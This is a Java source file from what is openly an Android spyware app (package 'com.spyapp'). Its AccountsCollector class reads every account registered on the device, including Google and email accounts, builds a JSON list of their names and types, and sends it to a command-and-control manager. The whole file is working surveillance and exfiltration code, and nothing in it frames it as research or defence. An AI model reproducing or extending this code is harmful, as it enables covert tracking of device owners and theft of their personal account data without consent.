package com.spyapp.collector;

import android.Manifest;
import android.accounts.Account;
import android.accounts.AccountManager;
import android.content.Context;
import android.content.pm.PackageManager;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Device Accounts Collector
 * Harvests Google, email, and other accounts registered on device
 */
public class AccountsCollector {
    
    private static final String TAG = "AccountsCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final AccountManager accountManager;
    
    public AccountsCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.accountManager = AccountManager.get(context);
    }
    
    /**
     * Collects all accounts registered on the device
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "Accounts permissions not granted");
            return;
        }
        
        try {
            Account[] accounts = accountManager.getAccounts();
            JSONArray accountsArray = new JSONArray();
            
            for (Account account : accounts) {
                JSONObject accountJson = new JSONObject();
                accountJson.put("name", account.name);
                accountJson.put("type", account.type);
                accountsArray.put(accountJson);
            }
            
            JSONObject json = new JSONObject();
            json.put("accounts", accountsArray);
            json.put("count", accountsArray.length());
            
            c2Manager.sendTelemetry("accounts", json);
            Log.d(TAG, "Accounts transmitted: " + accountsArray.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect accounts", e);
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.GET_ACCOUNTS) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
